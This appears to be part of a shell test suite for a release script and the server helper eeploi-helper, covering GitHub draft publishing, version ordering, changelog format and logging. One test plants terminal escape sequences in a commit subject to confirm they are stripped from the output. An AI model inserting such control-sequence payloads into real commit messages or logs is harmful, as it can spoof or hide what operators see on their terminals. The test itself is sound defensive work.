  GH_FAIL=tagrace rel_run y 1 "$name" " v1.2.3 was made on GitHub since the checks, so this version can't be released: the draft was not published; delete it with gh release delete v1.2.3 -R eeploi/helper and release a new version"
  rel_draft "$name"
  check "$name: no run again" test -z "$(grep -F 'run this again' <<< "$OUT")"
  rel_reset
  rel_left publish "release: publishing fails" "could not publish the draft"
  rel_reset

  name="release: publishing fails, and GitHub can't be asked after"
  GH_FAIL=noview rel_run y 1 "$name" " publishing v1.2.3 gave an error, and GitHub could not say whether it is published (HTTP 502: Bad Gateway): check gh release view v1.2.3 -R eeploi/helper. Still a draft: $REL_UNDO. Published: the version is released"
  rel_draft "$name"
  rel_reset

  GH_FAIL=late rel_run y 1 "release: an error after GitHub published it" \
    " publishing v1.2.3 gave an error, but GitHub shows it published: check gh release view v1.2.3 -R eeploi/helper before anything else"
  rel_reset

  GH_IMMUTABLE=false rel_run y 1 "release: a release that is not immutable" \
    " v1.2.3 is published, but not as an immutable release with only eeploi-helper and eeploi-helper.minisig (false false eeploi-helper,eeploi-helper.minisig): check it and the repository's settings"
  rel_reset

  GH_FAIL=swap rel_run y 1 "release: a file changed before publishing, seen in the published release" \
    " the published eeploi-helper is not the signed file"
  rel_reset

  name="release: a new version"
  rel_run y 0 "$name" " published: v1.2.3, immutable"
  for want in "RELEASED" "  eeploi-helper 1.2.3" "SHA-256            $(rsha "$REL/repo/eeploi-helper")" " signed, signature checks out" \
    " draft created, files match" "Tag                v1.2.3  on ${REL_HEAD:0:7}" "Key                $REL_KEYID"; do
    rel_expect 0 "$name: shows $want" "$want"
  done
  check "$name: the draft on the checked commit" grep -qx "release create v1.2.3 eeploi-helper eeploi-helper.minisig -R eeploi/helper --draft --target $REL_HEAD --title eeploi-helper 1.2.3 --notes See CHANGELOG.md." "$REL/gh/log"
  check "$name: published after its files were checked" test "$(sed -nE 's/^release (create|download|edit) .*/\1/p' "$REL/gh/log" | paste -sd ' ' -)" = "create download edit download"
  check "$name: the only edit publishes the draft" test "$(grep '^release edit' "$REL/gh/log")" = "release edit v1.2.3 -R eeploi/helper --draft=false"
  check "$name: the tag on GitHub, made by publishing" test "$(rel_git --git-dir="$REL/origin.git" rev-parse refs/tags/v1.2.3)" = "$REL_HEAD"
  check "$name: the tag here too" test "$(rel_git -C "$REL/repo" rev-parse refs/tags/v1.2.3)" = "$REL_HEAD"
  rel_reset
else
  echo "note: script or timeout is not installed, bin/release runs skipped (CI runs them)"
fi
# The tag only on GitHub: the checks fetch it.
rel_git -C "$REL/repo" tag -a v1.2.3 -m v1.2.3
rel_git -C "$REL/repo" push -q origin refs/tags/v1.2.3
rel_git -C "$REL/repo" tag -d v1.2.3 > /dev/null
rel_check 1 "release: the tag of this version stops the checks" "  ✗ v1.2.3 already exists: releases are immutable, release a new version"
rel_reset
# Releases only go up, each part compared as a number (D-35). rel_tag <tag>: a tag only on GitHub, as above.
rel_tag() { rel_git --git-dir="$REL/origin.git" update-ref "refs/tags/$1" "$REL_HEAD"; }
rel_tag v1.2.2
rel_tag v1.1.10
rel_tag v9.0.0-rc1
rel_tag vnext
rel_check 0 "release: higher than every v* tag" "  ✓ 1.2.3 is higher than every released version"
# The previous release: the highest of those, by number.
rel_expect 0 "release: the previous version, the highest tag" "Previous version   1.2.2   (v1.2.2)"
rel_tag v1.10.0
rel_check 1 "release: lower than a v* tag, by number" "  ✗ 1.2.3 is not higher than 1.10.0: releases only go up"
rel_expect 1 "release: the previous version by number, not text" "Previous version   1.10.0   (v1.10.0)"
rel_reset
rel_tag v2.0.0
rel_check 1 "release: lower than a v* tag, by its major" "  ✗ 1.2.3 is not higher than 2.0.0: releases only go up"
rel_reset
rel_tag v01.2.3
rel_tag v1.2.99999
rel_check 0 "release: a tag self-update would refuse doesn't count" "  ✓ 1.2.3 is higher than every released version"
rel_expect 0 "release: nor as the previous version" "Previous version   none"
rel_reset
rel_git -C "$REL/repo" tag v2.0.0
rel_check 0 "release: a tag only here doesn't count" "  ✓ 1.2.3 is higher than every released version"
rel_reset

# What changed since the previous release: its commits and eeploi-helper's lines, never a diff.
# rel_empty <subject>: a commit with no change, on GitHub too.
rel_empty() {
  if ! { rel_git -C "$REL/repo" commit -q --allow-empty -m "$1" && rel_git -C "$REL/repo" push -q origin main; }; then
    failure "rel_empty: $1 not committed and pushed" ""
  fi
}
rel_tag v1.2.2
rel_empty "server-reboot: reboot the server → café.example (#37)"
rel_empty $'a subject with \033[2Jcolour\tand a tab\xc2\x9b\r'
rel_commit eeploi-helper "$REL_HELPER"$'# one line more\n'
rel_check 0 "release: the changes since the previous release, UTF-8 kept" "  ✓ Changes since v1.2.2: 3 commits, eeploi-helper +1 −0 lines
      #37 server-reboot: reboot the server → café.example
      a subject with [2Jcolourand a tab
      eeploi-helper"
check "release: no control character from a subject" test -z "$(grep -F $'\033' <<< "$OUT")"
check "release: no C1 control (CSI) from a subject" test -z "$(LC_ALL=C grep -F $'\xc2\x9b' <<< "$OUT")"
for n in 1 2 3 4 5 6 7; do rel_empty "change $n"; done
rel_check 0 "release: 10 commits are listed" "      change 7"
rel_empty "change 8"
rel_check 0 "release: more than 10 are counted, not listed" "  ✓ Changes since v1.2.2: 11 commits, eeploi-helper +1 −0 lines
      see them with: git log --oneline v1.2.2..$(rel_git -C "$REL/repo" rev-parse --short HEAD)"
check "release: no subject of the 11" test -z "$(grep -F 'change 8' <<< "$OUT")"
rel_reset
rel_git -C "$REL/repo" push -q origin "$(rel_git -C "$REL/repo" commit-tree -m elsewhere "HEAD^{tree}"):refs/tags/v1.2.2"
rel_check 1 "release: a previous release outside main's history" "  ✗ v1.2.2 is not in the history of $(rel_git -C "$REL/repo" rev-parse --short HEAD)"
rel_reset
REL_LT=$(sed -n '/^version_lt() {/,/^}/p' "$ROOT/bin/release")
check "release: has version_lt" test -n "$REL_LT"
check "release: version_lt is the helper's" test "$REL_LT" = "$(sed -n '/^version_lt() {/,/^}/p' "$HELPER")"
# What bin/release runs, its quoted text (the messages) left out; a "$(…)" stays, it runs.
REL_CODE=$(sed -E 's/"([^"$]|\$[^("])*"//g' "$ROOT/bin/release")
check "release: nothing pushed, no tag moved, no release file replaced or deleted" \
  test "$(grep -cE -e 'git push' -e 'git tag' -e 'gh release (upload|delete)' -e '--clobber' <<< "$REL_CODE")" -eq 0
# gh api only once, to read whether immutable releases are on: a GET, no method, fields or input.
check "release: gh api only reads immutable-releases" test "$(grep -c 'gh api' "$ROOT/bin/release")" = 1
# shellcheck disable=SC2016 # bin/release's own line, as written
check "release: that read is a plain GET" \
  grep -qxF 'immutable_on=$(gh api "repos/$REPO/immutable-releases" --jq .enabled) || fail "GitHub did not say whether $REPO has immutable releases"' "$ROOT/bin/release"
check "release: it starts as a draft on the checked commit" grep -qE '^gh release create .* --draft --target  \\$' <<< "$REL_CODE"
check "release: one gh release edit, which publishes the draft" \
  test "$(grep -E 'gh release edit' <<< "$REL_CODE" | grep -cE 'gh release edit +-R +--draft=false( |$)')/$(grep -cE 'gh release edit' <<< "$REL_CODE")" = 1/1

echo "== changelog"
# On every pull request, so the shape bin/release needs never drifts (D-34): ## Unreleased first, and no date
# or "unreleased" in a version's heading. Whether Unreleased is empty only matters at release.
# changelog_shape <file>: passes when the file has that shape.
# A year is any 20xx; "unreleased" anywhere but in the one ## Unreleased heading.
changelog_shape() {
  [ "$(awk '/^## / { print; exit }' "$1")" = "## Unreleased" ] \
    && [ "$(grep -ciE '^#.*unreleased' "$1")" = 1 ] && ! grep -qE '^#.*20[0-9]{2}' "$1"
}
check "CHANGELOG.md: Unreleased first, no dates" changelog_shape "$ROOT/CHANGELOG.md"
printf '# Changelog\n\n## 1.2.3\n\n## Unreleased\n' > "$WORK/changelog-order"
printf '# Changelog\n\n## Unreleased\n\n## 1.2.3 (2026-11-22)\n' > "$WORK/changelog-date"
printf '# Changelog\n\n## Unreleased\n\n## 1.2.3 (22 Nov 2026)\n' > "$WORK/changelog-day"
printf '# Changelog\n\n## Unreleased\n\n## 1.2.3 (Unreleased)\n' > "$WORK/changelog-unreleased"
printf '# Changelog\n\n## Unreleased\n\n## 1.2.3 - unreleased\n' > "$WORK/changelog-dash"
for bad in order date day unreleased dash; do
  if changelog_shape "$WORK/changelog-$bad"; then failure "CHANGELOG.md: refused, $bad" "passed"; else pass; fi
done

echo "== system log"
ok "logs the call" "log: eeploi-helper: eeploi: vhost-enable example.com" vhost-enable example.com
IN=$'-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIU\n-----END CERTIFICATE-----' ok "logs the arguments, never stdin" $'log: eeploi-helper: eeploi: ssl-write example.com\n' ssl-write example.com
lacks "not the version" "log:" version

echo
echo "$PASS passed, $FAILED failed"
if [ "$FAILED" -gt 0 ]; then
  echo "Failed:$FAILURES"
  exit 1
fi
